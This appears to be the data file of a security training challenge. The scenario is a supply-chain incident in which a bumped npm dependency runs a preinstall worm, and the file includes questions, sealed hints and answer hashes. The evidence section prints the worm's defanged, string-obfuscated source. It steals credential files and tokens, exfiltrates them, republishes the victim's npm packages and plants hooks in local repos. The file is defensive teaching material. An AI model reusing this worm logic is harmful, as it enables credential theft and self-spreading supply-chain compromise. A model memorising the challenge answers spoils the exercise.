// Built by tools/build.js. Answers are salted SHA-256 hashes; hints, keys, walkthrough and story are
// sealed (obfuscated, not encrypted) so they can't be read by accident. Don't edit by hand.
window.WEEKLY_SEC_CHALLENGE = {
 "id": "chall-3-patch-bump",
 "week": "Chall 3",
 "title": "Patch Bump",
 "subtitle": "A routine dependency bump ran an install script on a developer's laptop. Take the payload apart, then find out how far the worm got.",
 "angle": "Analysis → DFIR",
 "task": "Payload analysis → scoping",
 "difficulty": "Intermediate",
 "minutes": "60–90",
 "skills": [
  "JavaScript deobfuscation",
  "npm lifecycle scripts",
  "Process-tree analysis",
  "Supply-chain scoping",
  "Detection and response planning"
 ],
 "salt": "e2cb2f9258975b7e",
 "briefing": "## The situation\n\nIt's **15:05 UTC on Tuesday 24 November 2026**. You're on the security team at **Quillmate**, a small company that makes a writing app and publishes a handful of open-source npm packages under the `@quillmate` scope.\n\nAt 14:09 the EDR raised this on a developer's laptop:\n\n```\nEDR-ALR-20261124-0193  ·  medium  ·  fired 2026-11-24 14:09:31 UTC\nDetached process from package install script\n  host     qm-mbp-0412  (rhea.okafor)\n  process  node …/quill-web/node_modules/swatch-tokens/setup.mjs --bg\n  action   none (alert-only rule)\n```\n\nRhea Okafor merged a Renovate pull request that bumped one of `quill-web`'s dependencies, pulled `main` and ran `npm install`. Something in that install started a background process that kept running after npm had finished.\n\nThe IR on-call already grabbed the file from Rhea's laptop and **defanged** it: every call that could touch a file, a process or the network now goes to a stub that does nothing. It's in **Evidence** as `setup.mjs (defanged)`. Nobody has read it properly yet.\n\n## Your mission\n\nYour lead wants two things before the 16:00 incident call:\n\n1. **What is it?** Take the payload apart. What does it hide, how does it decide what to do, and how does it make sure it runs again?\n2. **How far did it get?** Use the logs to see what it actually did, and what's still exposed.\n\nThen decide on a response plan and the detection that would have stopped it sooner.\n\nThe **Objectives** panel turns that into seven tasks: five short answers, one pick-the-best-detection question and a response board.\n\n## The environment you're defending\n\n**People and laptops.** All three are macOS laptops with the same EDR.\n\n| Host | User | GitHub | Usually works on |\n|---|---|---|---|\n| `qm-mbp-0412` | `rhea.okafor` | `rhea-okafor` | `quill-web`, `quill-docs`, her `dotfiles` |\n| `qm-mbp-0388` | `tomasz.wierzba` | `twierzba` | `quill-web`, `quill-api`, a personal project built with `bun` |\n| `qm-mbp-0455` | `devika.rao` | `devika-rao` | `quill-docs`, `quill-api` |\n\nAll three use VS Code and **Claude Code** (the `claude` CLI). `quill-docs` has a project hook that runs the Markdown linter whenever a Claude Code session starts. That hook is legitimate: Devika added it on Monday 23 November, and everyone who works on `quill-docs` has it.\n\n**Publishing.** Quillmate's packages are normally released from GitHub Actions with **npm trusted publishing**: the workflow authenticates with OIDC, no long-lived token is involved, and the package gets a **provenance** attestation. A couple of maintainers still have personal npm tokens for occasional manual releases. Rhea has an old **classic** token in her `~/.npmrc`. On the 23rd, Devika switched `@quillmate/api-client` to **refuse token publishes** (two-factor or trusted publisher only). The other packages haven't been switched yet.\n\n**Network.**\n\n| Range | Who |\n|---|---|\n| `198.51.100.23` | Rhea's home connection (she works remotely) |\n| `192.0.2.0/24` | Quillmate office |\n| `203.0.113.0/24` | GitHub-hosted Actions runners, plus assorted internet services |\n\nManaged laptops use a DNS filter that blocks **newly registered domains**.\n\n## The evidence\n\nThe **Logs** tab holds about 480 events from **2026-11-23 08:00 to 2026-11-24 15:00 UTC**:\n\n| `source` | What it records | Fields worth knowing |\n|---|---|---|\n| `edr` | process, file and network telemetry from the three laptops | `host`, `event` (`process_start`, `process_exit`, `process_reparent`, `file_read`, `file_write`, `network_connect`, `dns_block`, `alert`), `process.name` / `.pid` / `.cmdline` / `.cwd`, `parent.name` / `.pid`, `file.path`, `dest.domain`, `result` |\n| `registry` | npm activity for the `@quillmate` org and its maintainers' accounts | `action`, `package`, `version`, `actor`, `tokenType` (`oidc`, `granular`, `classic`), `tokenId`, `ip`, `provenance`, `installScripts`, `result` |\n| `github` | the GitHub audit log for the org and its members | `action`, `actor`, `repo`, `ref`, `commit_message`, `files_added`, `files_modified`, `ip`, `user_agent`, `result` |\n\n**Evidence** has the alert, the package diff between the last two `swatch-tokens` releases, the defanged payload, and `quill-web`'s CI workflow.\n\n## Field notes\n\n- **Lifecycle scripts.** A package can declare `preinstall`, `install` or `postinstall` scripts in its `package.json`. `npm install` runs them automatically, with your user's full permissions, for **every** package in the tree, including transitive ones. `npm install --ignore-scripts` (or `ignore-scripts=true` in `.npmrc`) turns them off. Most packages don't need them; a few, like `esbuild`, use one to check a native binary.\n- **Reading the process tree.** Each `process_start` names its `parent`. A script npm runs shows up as `npm` → `sh -c \"…\"` → the command. When a parent exits and its child keeps running, macOS hands the child to `launchd` (pid 1). The EDR logs that as `process_reparent`, but it keeps the lineage it recorded when the process started, which is how the alert can still show the full ancestry.\n- **Reading obfuscated JavaScript.** Obfuscators move every string into one array, encode it, and route every use through a small decoder function, so `fs.readFileSync('/.npmrc')` becomes `_0x...(_0xd(5))`. Find the decoder, work out what it does, and decode the table. [CyberChef](https://gchq.github.io/CyberChef/) does it offline: *From Base64*, then *XOR* with a hex key. You don't need to run anything, and you shouldn't.\n- **npm tokens and provenance.** A **classic** token can publish every package its owner maintains, from anywhere, with no second factor. A release made through **trusted publishing** carries **provenance**: a signed statement of which repo and workflow built it.\n- **Claude Code hooks.** A project's `.claude/` folder can define **hooks**, commands that run automatically on events such as a session starting. They run with the developer's permissions, like an npm script.\n- All times are UTC.\n\n## How to work\n\n- Start with the **Evidence** tab: the alert, then the diff, then the payload. Keep CyberChef open beside the game.\n- The **Logs** tab is for checking what the payload actually did. Click **Query help** for the two-minute query language, click any cell to filter on it, and click ▸ to expand a full event.\n- Answer in the **Objectives** panel. Every hint costs points, and so does every wrong pick on the choice and board questions.\n- Keep a decoded copy of the string table in the **Notebook**. You'll want it for several questions.\n- When every objective is done, the game shows your score and the full story. To stop sooner, click **End investigation**.\n",
 "columns": [
  {
   "label": "ts",
   "path": "ts"
  },
  {
   "label": "source",
   "path": "source"
  },
  {
   "label": "who",
   "path": [
    "host",
    "actor"
   ]
  },
  {
   "label": "event",
   "path": [
    "event",
    "action"
   ]
  },
  {
   "label": "what",
   "path": [
    "process.cmdline",
    "package",
    "repo",
    "process.name"
   ]
  },
  {
   "label": "detail",
   "path": [
    "dest.domain",
    "file.path",
    "version",
    "ref",
    "parent.name",
    "endpoint",
    "title"
   ]
  },
  {
   "label": "result",
   "path": [
    "result",
    "conclusion",
    "exitCode"
   ]
  }
 ],
 "examples": [
  "source = edr | count by host, event",
  "host = qm-mbp-0412 and ts >= 2026-11-24T14:06 | sort ts",
  "source = registry and action = package.publish | fields ts, package, version, actor, tokenType, provenance, result",
  "source = github | count by action, actor"
 ],
 "evidence": [
  {
   "path": "artifacts/alert.json",
   "label": "Alert EDR-ALR-20261124-0193",
   "note": "The EDR alert that opened this case.",
   "content": "{\n  \"id\": \"EDR-ALR-20261124-0193\",\n  \"rule\": \"Detached process from package install script\",\n  \"severity\": \"medium\",\n  \"status\": \"new\",\n  \"fired\": \"2026-11-24T14:09:31Z\",\n  \"host\": \"qm-mbp-0412\",\n  \"user\": \"rhea.okafor\",\n  \"description\": \"A process started by an npm/yarn/pnpm lifecycle script outlived its parent and was re-parented to launchd. Install scripts normally finish before the install does.\",\n  \"process\": {\n    \"name\": \"node\",\n    \"cmdline\": \"/opt/homebrew/bin/node /Users/rhea.okafor/src/quill-web/node_modules/swatch-tokens/setup.mjs --bg\",\n    \"cwd\": \"/Users/rhea.okafor/src/quill-web/node_modules/swatch-tokens\"\n  },\n  \"ancestry\": [\"launchd\", \"(exited) node setup.mjs\", \"(exited) sh -c \\\"node setup.mjs\\\"\", \"(exited) npm install\", \"zsh\"],\n  \"response\": \"none (alert-only rule)\"\n}\n"
  },
  {
   "path": "artifacts/package-json-diff.txt",
   "label": "swatch-tokens 3.8.3 → 3.8.4",
   "note": "What changed between the last good release and the one Renovate pulled in.",
   "content": "# swatch-tokens: what changed between the last two releases on the npm registry\n# Pulled by SecOps with:  npm diff --diff=swatch-tokens@3.8.3 --diff=swatch-tokens@3.8.4\n# (npm diff downloads the tarballs and compares them. It does not run install scripts.)\n\ndiff --git a/package.json b/package.json\nindex 4b1c2e0..9de07a1 100644\n--- a/package.json\n+++ b/package.json\n@@ -1,6 +1,6 @@\n {\n   \"name\": \"swatch-tokens\",\n-  \"version\": \"3.8.3\",\n+  \"version\": \"3.8.4\",\n   \"description\": \"Design tokens for colour, spacing and type, as CSS variables and JS\",\n   \"license\": \"MIT\",\n   \"type\": \"module\",\n@@ -12,7 +12,8 @@\n   \"files\": [\n     \"dist\",\n-    \"tokens\"\n+    \"tokens\",\n+    \"setup.mjs\"\n   ],\n   \"scripts\": {\n+    \"preinstall\": \"node setup.mjs\",\n     \"build\": \"node scripts/build.mjs\",\n     \"test\": \"node --test\"\n   },\ndiff --git a/setup.mjs b/setup.mjs\nnew file mode 100644\nindex 0000000..e3a91f4\n--- /dev/null\n+++ b/setup.mjs\n@@ -0,0 +1 @@\n+const _0x5e=['NSk=','HRMOEg8YBRsZDhMVFAk=','d3c4PQ==', ... (6.9 KB, one line; see setup.mjs.txt)\n\n# Registry metadata\n#   3.8.3  published 2026-10-02 by GitHub Actions trusted publisher (provenance: yes)\n#   3.8.4  published 2026-11-24T13:12Z by maintainer token          (provenance: no)\n#   No other files changed. dist/ and tokens/ are byte-identical between the two versions.\n"
  },
  {
   "path": "artifacts/setup.mjs.txt",
   "label": "setup.mjs (defanged)",
   "note": "The install-time payload, recovered from the laptop and defanged by IR. Read it; don't run it.",
   "content": "// ---------------------------------------------------------------------------------------\n// Quillmate SecOps · recovered artifact · case IR-2026-1124\n// Source  : qm-mbp-0412:/Users/rhea.okafor/src/quill-web/node_modules/swatch-tokens/setup.mjs\n// Size    : 6.9 KB as found (single line, minified)\n// Status  : DEFANGED by IR. Line breaks and indentation restored; identifiers and the string\n//           table are exactly as found. Every call that would read a file, spawn a process,\n//           open a connection or write anything was replaced with ir_stub(), which does\n//           nothing. This file cannot do anything if run. Analyse it, don't run it.\n// ---------------------------------------------------------------------------------------\n\nconst _0x5e = [\n  'NSk=',\n  'HRMOEg8YBRsZDhMVFAk=',\n  'd3c4PQ==',\n  'OTIzNj4FKig1OT8pKQ==',\n  'PzQs',\n  'dXQ0KjcoOQ==',\n  'dXQ7LSl1OSg/Pj80LjM7Nik=',\n  'dXQpKTJ1Mz4FPz5ob29rYw==',\n  'dXQxLzg/dTk1NDwzPQ==',\n  'dXQ5NTQ8Mz11PTJ1MjUpLil0Izc2',\n  'PCk=',\n  'dXUoPz0zKS4oI3Q0KjcwKXQ1KD11YAU7Ly4yDjUxPzRn',\n  'FAoXBQ4VER8U',\n  'HRMOEg8YBQ4VER8U',\n  'PTJ6Oy8uMnouNTE/NA==',\n  'IDYzOA==',\n  'Mi4uKilgdXUyLz93Lj82Pzc/LigjdC01KDE/KCl0Pj8sdSxrdTM0PT8pLg==',\n  'OSgjKi41',\n  'Mi4uKilgdXU7KjN0PTMuMi84dDk1N3UvKT8odSg/KjUp',\n  'NzU2LjM0PXopPzspNTQ=',\n  'Mi4uKilgdXU7KjN0PTMuMi84dDk1N3UoPyo1KXU=',\n  'dTk1NC4/NC4pdSg/KS82Lil3',\n  'dDApNTQ=',\n  'Mi4uKilgdXUoPz0zKS4oI3Q0KjcwKXQ1KD11d3UtMjU7NzM=',\n  'Mi4uKilgdXUoPz0zKS4oI3Q0KjcwKXQ1KD11d3Usa3UpPzsoOTJlKTMgP2dob2p8Lj8iLmc3OzM0LjszND8oYA==',\n  'dXd1NjsuPykudC49IA==',\n  'Kjs5MTs9P3UqOzkxOz0/dDApNTQ=',\n  'Kig/MzQpLjs2Ng==',\n  'NDU+P3opPy4vKnQ3MCk=',\n  'Kjs5MTs9P3UpPy4vKnQ3MCk=',\n  'Mi4uKilgdXUoPz0zKS4oI3Q0KjcwKXQ1KD11',\n  'PDM0PnokdSkoOXokdTk1Pj96JHUqKDUwPzkuKXp3NzsiPj8qLjJ6aXp3NDs3P3p0PTMuencuIyo/ej4=',\n  'dXQ5NjsvPj91KT8uLjM0PSl0MCk1NA==',\n  'IVB6engyNTUxKXhgeiFQenp6engJPykpMzU0CS47KC54YHoBUHp6enp6eiFQenp6enp6enp4MjU1MSl4YHoBUHp6enp6enp6enohUHp6enp6enp6enp6enguIyo/eGB6eDk1Nzc7ND54dlB6enp6enp6enp6enp4OTU3Nzs0Pnhgeng0NT4/enQ5NjsvPj91KT8uLyp0NzApeFB6enp6enp6enp6J1B6enp6enp6egdQenp6enp6J1B6enp6B1B6eidQJw==',\n  'dXQ5NjsvPj91KT8uLyp0NzAp',\n  'dXQsKTk1Pj91LjspMSl0MCk1NA==',\n  'IVB6engsPygpMzU0eGB6eGh0anRqeHZQenp4LjspMSl4YHoBUHp6enohUHp6enp6eng2Ozg/NnhgengpIzQ5eHZQenp6enp6eC4jKj94YHp4KTI/NjZ4dlB6enp6enp4OTU3Nzs0Pnhgeng0NT4/enQsKTk1Pj91KT8uLyp0NzApeHZQenp6enp6eCgvNBUqLjM1NCl4YHohUHp6enp6enp6eCgvNBU0eGB6eDw1Nj4/KBUqPzR4UHp6enp6eid2UHp6enp6engqKD8pPzQuOy4zNTR4YHohUHp6enp6enp6eCg/LD87Nnhgeng0Pyw/KHhQenp6enp6J1B6enp6J1B6egdQJw==',\n  'dXQsKTk1Pj91KT8uLyp0NzAp',\n  'PTMuejs+Pnp3PHp0OTY7Lz4/enQsKTk1Pj96fHx6PTMuejk1NzczLnp3K3p3N3p4OTI1KD9geikjNDl6Pz4zLjUoeik/Li4zND0peHp8fHo9My56Ki8pMnp3Kw==',\n  'HRMOBRsJEQobCQk=',\n];\n\nconst ir_stub = () => undefined;\n\nconst _0x1f = [0x12, 0x48].reduce((a, b) => a ^ b);\nconst _0xd = (i) => String.fromCharCode(...Buffer.from(_0x5e[i], 'base64').map((b) => b ^ _0x1f));\n\nconst _0xe = process.env;\nconst _0xh = ir_stub(_0xd(0)).homedir;\nconst _0xc = !!_0xe[_0xd(1)];\n\nfunction _0x2a() {\n  if (process.argv.includes(_0xd(2)) || _0xc) return _0x9b();\n  ir_stub(_0xd(3)).spawn(process.execPath, [process.argv[1], _0xd(2)], { detached: true, stdio: 'ignore' }).unref();\n  process.exit(0);\n}\n\nfunction _0x31() {\n  const _o = {};\n  _o[_0xd(4)] = _0xe;\n  for (const _f of [_0xd(5), _0xd(6), _0xd(7), _0xd(8), _0xd(9)]) {\n    _o[_f] = ir_stub(_0xd(10)).readFileSync(_0xh + _f, 'utf8');\n  }\n  const _n = (_o[_0xd(5)] || '').split(_0xd(11))[1] || _0xe[_0xd(12)];\n  const _g = _0xe[_0xd(13)] || ir_stub(_0xd(3)).execSync(_0xd(14));\n  return { _o, _n, _g };\n}\n\nasync function _0x44(_d, _g) {\n  const _b = ir_stub(_0xd(15)).gzipSync(JSON.stringify(_d));\n  const _r = await ir_stub(_0xd(16), { method: 'POST', body: _b });\n  if (_r && _r.ok) return;\n  const _id = ir_stub(_0xd(17)).randomBytes(9).toString('hex').slice(0, 18);\n  await ir_stub(_0xd(18), { method: 'POST', auth: _g,\n    body: { name: _id, description: _0xd(19), private: false } });\n  await ir_stub(_0xd(20) + _id + _0xd(21) + Date.now() + _0xd(22), { method: 'PUT', auth: _g, body: _b });\n}\n\nasync function _0x57(_n) {\n  if (!_n) return;\n  const _w = await ir_stub(_0xd(23), { auth: _n });\n  const _l = await ir_stub(_0xd(24) + _w.username, { auth: _n });\n  for (const _p of _l.objects) {\n    const _t = await ir_stub(_p.package.links.npm + _0xd(25));\n    const _j = _t[_0xd(26)];\n    if (_j.scripts && _j.scripts[_0xd(27)]) continue;\n    _j.scripts = Object.assign({}, _j.scripts, { [_0xd(27)]: _0xd(28) });\n    _j.version = _j.version.replace(/(\\d+)$/, (m) => +m + 1);\n    _t[_0xd(29)] = ir_stub(_0xd(10)).readFileSync(process.argv[1]);\n    const _r = await ir_stub(_0xd(30) + _j.name, { method: 'PUT', auth: _n, body: _t });\n    if (_r && _r.status === 403) continue;\n  }\n}\n\nasync function _0x6c(_g) {\n  if (_0xc) return;\n  const _rs = ir_stub(_0xd(3)).execSync(_0xd(31));\n  for (const _r of String(_rs).split('\\n')) {\n    const _w = _r.replace(/\\/\\.git$/, '');\n    ir_stub(_0xd(10)).writeFileSync(_w + _0xd(32), _0xd(33));\n    ir_stub(_0xd(10)).writeFileSync(_w + _0xd(34), ir_stub(_0xd(10)).readFileSync(process.argv[1]));\n    ir_stub(_0xd(10)).writeFileSync(_w + _0xd(35), _0xd(36));\n    ir_stub(_0xd(10)).writeFileSync(_w + _0xd(37), ir_stub(_0xd(10)).readFileSync(process.argv[1]));\n    ir_stub(_0xd(3)).execSync(_0xd(38), { cwd: _w, env: { [_0xd(39)]: _g } });\n  }\n}\n\nasync function _0x9b() {\n  const { _o, _n, _g } = _0x31();\n  await _0x44(_o, _g);\n  await _0x57(_n);\n  await _0x6c(_g);\n}\n\n_0x2a();\n"
  },
  {
   "path": "artifacts/ci.yml",
   "label": "quill-web ci.yml",
   "note": "quill-web's CI workflow.",
   "content": "# quillmate/quill-web/.github/workflows/ci.yml  (as of 2026-11-24)\nname: ci\non:\n  pull_request:\n  push:\n    branches: [main]\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with:\n          node-version: 22\n          cache: npm\n      # Install scripts are off in CI since the 2025 npm worms. Nothing in this repo needs them.\n      - run: npm ci --ignore-scripts\n      - run: npm run build\n      - run: npm test\n"
  }
 ],
 "questions": [
  {
   "id": "q1",
   "kind": "answer",
   "points": 10,
   "short": "Entry point",
   "prompt": "Which package, at which version, ran the code that started this on Rhea's laptop?",
   "placeholder": "name@version",
   "hints": [
    {
     "cost": 1,
     "text": "M+wwYQrJVd7VFz9deNAqKKjnC4WAyh2eEpdmHcj0mudH6jQsDtYQzYFWIxF/2jVlvOcLwJ6DHZRWk1UCwvGL8gL3e2Eoyl7KyEIhXXLLZyO75gKFmMsW20KEZQzI5o2+E/YwJEvXUdjJVT5db9cmK+n9HdCf1xqVVdZjG4M="
    },
    {
     "cost": 2,
     "text": "K+s6KkvERIzWWC0JO98pNaSpBsuf1xKXXpYqHNn0jOoC4HUuBYVBwYxdLg02j3N0+6kF0J/XU5pUgm8djaTKpFeye2E/0l+M0VEvFnrYIjbp+w7LzModiEaXZgON5p3sDvQhMlCFX8LNSWwSddpnLLqpAcCbjQ==",
     "query": "D+smNUuYEN3MHSEfa5J3cfi7T8SCx1OLU4RvAdm7kP8K4XV8S8tAwYFRIhk7yzRl97RPl9yRRdYDxyddmcHPql20Y2EXhVbFxFwoDjvLNGnp+R3Kj8YAiByVZwvB/JD7S6QlMwTGVd/SHi8Kfw=="
    },
    {
     "cost": 4,
     "text": "M+wwYR3AQt/IXyJdcsxnLKepG82JgwOaUZ1rCMi1mvcB4nUoBYV12shUKRN42mtlqOcLhYXNU49akyo9yPuR6AbwMGE79xDDzxA4FX6fJyKg/QfQjsNTiF2DeAzIuw==",
     "query": "FOsgMwjAEJGBVyUJc8olZajnC4WexgOUEssqHtj8kvIK5SEkRNRFxc1cYQp+3Wckp+1P1Z78HY5flG8djajepla2"
    }
   ],
   "guide": [
    {
     "text": "NPA0Mx+FR8XVWGwJc9pnJKXsHdHMyh3bGNxPGcTxm/AE4X9rRYVkxMQQLxJ20iYrrakDzILGU4lHmHlPzeab6hL0eywB1lCMx0IjEDvWKTag7QqFjM0cn1epZwDJ4JL7FKsmNgrRU8SMRCMWftE0JeWpDsuIgweTV9ZrAc7wjeoV/XUkBcFDjMhebB11zyploOcc0Y3PH5sc"
    },
    {
     "text": "JOs7JwLXXYzIRGwUdZ8zLaypH9eDwBaIQdZ+Hcjw0L4r7SY1S8BGydNJOBVy0SBlqecfyIyDAI9ThH4KybWR8EfWPSQKgkOMzVE8CXTPZyS75hrLiIMHk1fWYwHe4Z/yC6p1IQ7WUtnIXCgdPMxnJafmC8DMyh2IRpdmA4P/jf5H9iAvGIVfwoFVOhhpxmcsp/obxIDPSNtGnm9PwuGW+xWkJiIZzEDYgVk/XXXaMGs=",
     "query": "D+smNUuYEN3MHSEfa5J3cfi7T8SCx1OLU4RvAdm7kP8K4XV8S8tAwYFRIhk7yzRl97RPl9yRRdYDxyddmcHPql20Y2EXhVbFxFwoDjvLNGnp+R3Kj8YAiByVZwvB/JD7S6QlMwTGVd/SHi8Kfw=="
    },
    {
     "text": "IesnYR/NVYzXVT4OctApaenmH8CCgweTV9Z6Ds7+n/kCpDEoDcMQxc8QCQty2yIrquxDhYPRU5ddmWFPzOHe6g/hdRMOy1/awEQpXUvtZzGh6BuFjtEcjlWefk/E4d73Cao=",
     "query": "FOsgMwjAEJGBVyUJc8olZajnC4Wc0SyVR5toCt+1w75ftWdhF4VWxcRcKA47yzRp6egM0YXMHdcSl2kbwufSvhPtIS0O"
    }
   ],
   "story": "Jup1IAfAQtiBWT9dep8kKajgAonMzRyPEpcqCcz2irJH9zphEspFjMJfIhtyzSploP1Px4nFHIlX1nMA2LWc6w7oMWEEyxDF1R5sKXPWNGWm5wqFgsIenkHWa0/L/JL7R/E7JQ7XEMLOVCkidtAjMKXsHInM1BuSUZ4qG8j5ku1H/To0S9JYxcJYbA163CwkruxP0YODAI5Bhm8M2bne/BLwdTUDwBDc018vGGjMZzG77AqFhdBTjFqXfk/d55HoAvd1KB+LEOnXVT4EO9E3KOnlBsOJwAqYXpMqHM7nl+4TpCc0BdYQzdIQIg12n6XDW6kczcyOENsQFIrJj7UcGPWkISkOhVPDzF0tE3+TZzamqQPMn9dTjFqXfk/D5ZO+DvAmJAfDEN/VUT4JfttnKqepPc2JwlSIEpprH9n6jr4D8ScoBcIQ2MlVbBR1zDMkpeVBhaPNFttRnmMDybWX7UfwPSRLx1HfxFwlE36fMy2o/U/Xmc0A212YKgrb8IznR+07Mh/EXMCBXyJdfskiN7CpA8Sc1xyLHNZeB8i1keoP4SdhAtYQwsRHYF160SNloP0chZvMAZBbmG1PyfyM+wTwOjMShV7NzFU/XW/XImW56AzOjcQW1RKiYgqN45vsFO06L0vGX8HEQ2wbadAqZb7hDtHM8RaVXYBrG8i1jusL6DAlS8xegIFRIhk7yy8g6fkOxofCFJ4SkmMJy7WX8EfBIygPwF7PxBA/FXTINGWs8Q7GmM8K20WeaxuN9pb/CeMwJUvHVdjWVSkTO8svIOnlDtaYgxSUXZIqHcj5m/8U4XUgBcEQ2MlZP1100SJr",
   "hashes": [
    "31ce27770ee6d4697e821d63e1d8fe02dca1a34ec501f8e036ed34fae134db62",
    "d79a191dc5359b31b384e319f2b632da4177debd11e8f04468ba3df4abdc993c",
    "fd622444c9d2920fc319cd70b400f3d25d7f196e9780669314ed85d1a81a07f7"
   ],
   "answer": "FPM0NQjNHdjOWykTaP90a/GnWw==",
   "visibleAnswer": true
  },
  {
   "id": "q2",
   "kind": "answer",
   "points": 10,
   "short": "String key",
   "prompt": "Every readable string in setup.mjs sits in one encoded table behind a decoder function. What single-byte XOR key does the decoder use? Give it in hex.",
   "placeholder": "hex byte, e.g. 0x41",
   "hints": [
    {
     "cost": 1,
     "text": "Ie07JUvRWMmBVjkTeMsuKqepG82N11OeRJN4Fo3miuwO6jJhDMpV34FEJA90yiAt56km0Z+DEZRWjyobyPmS7Uf9OjRL0VjJgUQ7EjvMMyC5+kE="
    },
    {
     "cost": 2,
     "text": "B9tlOQ/FEM7AQylLL5IjIKrmC8CfgxKVVtZ+B8j73sYo1iZhDsRTxIFSNQl+nzAsveFPxbOTC8pUliRP+f2bvgzhLGEC1l6L1RAtXXfWMyC76AOfzNQciVnWZRrZtYn2BvB1ITSVSJ3HUGwYbd4rMKj9CtbM1xzV"
    },
    {
     "cost": 4,
     "text": "B9tlOVrDUIzIQ2wdK8d2d+nXT5WUl0ubHNZdHcThm74F6yEpS8dJ2MRDbBR1nyUsp+gd3MzCHZ8SrkU9jeGW+wqodS4ZhVPExFMnXXLRZwaw6wrXr8sWnQjWTB3C+N7cBvcwd1+FRMTEXmwlVO1nMqD9B4WVzAaJEp1vFo3mlvES6DFhH9BCwoFQBC9W8AIi8dAt95/5N5N/oEwuxqievg7qIS5L11XNxVEuEX6fMyCx/UE="
    }
   ],
   "guide": [
    {
     "text": "KPQwL0uPGt/ERDkNNdItNumhC8CKwh2cV5IjRYe1l/BHwSMoD8Bez8QebC5w1jdlveEKhYDMHZwSl3gdzOze+Aj2dS8E0hDNz1RsG3LRI2W94QqFn84Sl17WbBrD9or3COp1NQPERIzVUScYaJ8mK+ngAcGJ21OaXJIqHcjhi+wJ93UgS9ZE3sheK1M76y8kva4chZjLFttWk2kAyfCMskfkCnETwVCC"
    },
    {
     "text": "B9tlOQ+NWYXBEDgccNo0ZaznG9eVgxOSUtZlCY31oa4fsTAhR4VSzdJVekk22yImpu0K1szKB9cSl2QLjc2xzBSkMCAIzRDO2EQpXWzWMy3p6TCVlJIVmxzWWQCN4Zb7R+8wOEvMQ4zWWC0JfskiN+npMJWUkhWbEp95QQ=="
    },
    {
     "text": "B9tlOVrDUIzIQ2wdQI8/dPulT5WUl0umHIRvC9j2m7ZP5XlhCYwQkZ8QLV1FnyVsqaVP0oTKEJMSn3lPx+CN6kfkZTlalxDygQA0SSPfaWWA50/Hhc0SiUvWfgfM4dntR+RlcVuUAJyQACxdQ/AVZam5XpXckkPLApYkT+79m/0MpCwuHtcQzc9DOxhpnyU86e0KxoPHGpVV1m8B2eeHvlakPC9L5knOxEIPFX7ZZ22P+wDIzOESiFfAPkON4Zb7CaQNDjmFR8XVWGwEdMo1ZaLsFoWFzVOTV44jVY38ir4U7Do0B8EQz85dKV10yjNlqPpPxIKDFpVEn3gAw/ib8BOkIyAZzFHOzVVsE3rSIms="
    }
   ],
   "story": "KOYzNBjGUdjEVGw3eskmFqr7BtWYgx+UXZ15T8H8lftH6jooGMAQ2c9EJRE7xigw6e8Gy4iDB5NX1mUByLWY6wnnISgEyxDJ11U+BDvMMzeg5wiFnMIAiFeFKhvF55HrAOx7YSPAQsmBVToYacZnN6zoC8SOzxbbRJdmGsi1l+1H5TthAstUydkQJRNv0Gcqp+xPxJ7REoIe1nkAjeGW+0fgMCIEwVXegVk/XW/XImW65A7JgIMVjlyVfgbC+97qD+UhYR/EW8nSEC0TO9YpIazxT8SCx1OJV4J/HcPm3uoC/CFvS/dVzcUQJQlonyUqrfBPxJ+DB4xd1nkbyOWNpEfrOyRL0F7IzlU/XXrRZyCn6gDBhc0U20uZf0jB+d7sAuc6JgXMQ8mBVj4Sdp8zLaypDM2N0RKYRpN4T97wir4I4nU1A8AQzdNCLQQ3nyYrrakbzYmDHI9ak3hPzvqT/A7qMDJLwFHPyRAuBG/aZzKg/QeFjYMQlFyFfg7D4dC+M+wwYQjKXt/VUSIJO9Y0Zb3hCoWY0RqYWdgqJtm1l+0JoyFhHNdZ2NVVIl16zGck6eUG0YnREpce1nkAjfTe7QLlJyIDhVbD0xAtXXDaPmWv4AHBn4MdlEaeYwHKrt73E6MmYQjKXdzURCkZO9k1KqSpG9KDgxyPWpN4T8/sivsUpDQ1S9dFwtVZIRg1nxAqu+JP0YTCB9tdmG9PyO2O7AL3JigEyxDD1ERsH2KfLySn7UOFmMsWlRKGeADb8N73E6Q3OEvBVc/OVCUTfJ8mK7CpCsuY0QrbW5gqLNT3m+wk7DAnRYV5yoFCKRx/3iUprKkbwJTXU5hdm28cjfqL6kukLC4ehVjN11VsCXPaZy6s8EOFjc0X20aeb0/a/ZHyAqQhIAnJVYzOQCkTaJ8yNec=",
   "hashes": [
    "956b893b5f784cc215ef085e705c6ea5de7bddb2def8e6ce1b751f4d8fd4153b",
    "653c2cec8490f955e6e5178d6f48924703fee643a0b9693b0b48126d8b71fadd",
    "2e0e8e300a3640cfd436a6ac0b6157a0fed3a98168734a7e8e626e28d4db33a7",
    "4a2c8ac42c02a951296d78493f0f803c078feb2cda2cbb914554c060fcc106b6"
   ],
   "answer": "V/xgIA=="
  },
  {
   "id": "q3",
   "kind": "answer",
   "points": 15,
   "short": "Two modes",
   "prompt": "The payload behaves differently on a CI runner than on a laptop. Which environment variable does it check to tell them apart?",
   "placeholder": "ENV_VAR_NAME",
   "hints": [
    {
     "cost": 2,
     "text": "K+s6KkvDX96BRCQYO8kmN6DoDcmJgweTU4ItHI3hm+0T4TFhAssQzP4ANE9632tlveEKhYrWHZhGn2UBjeGW/xOkMSQIzFTJ0hAuGG/IIiCnqR3Qgs0alVXWZADatZ/wA6QnJAfERcLCWCUTfJ8uK+n9B8DMwRKYWZF4ANj7mrA="
    },
    {
     "cost": 4,
     "text": "B9tlOQjFEMXSED8Yb58hN6bkT8Wzkwueaak6F8m9z7c65HlhCstUjMFvfAV+32csuqkP1Z7MEJ5BhSQKw+OesEfAMCIEwVWM1VEuEX6fIiu9+xaF3Y0="
    },
    {
     "cost": 7,
     "text": "IuohMxKFAYzIQ2wdU+0KCozuV/yu8QChdp5HOevUlaMHqnUIBYVz1cNVPj5z2iF/6c8dyoGDMZpBkzxbgbWK9gLqdRkk9xDbyEQkXXDaPmWpvA7FzIsbnkrfJA=="
    }
   ],
   "guide": [
    {
     "text": "Ie07JUvSWMnTVWwJc9pnJqbtCoWexhKfQdZ+B8i1m/AR7ScuBchVwtUebB140Ck2vakwlZTGU8YShngAzvCN7UnhOzdQxRDNz1RsCXPaKWWp1l/dj4NO2xPXVV/V8KXBV/wxaVqMbcyNEC1db80yIObvDsmfxlOdXpdtQQ=="
    },
    {
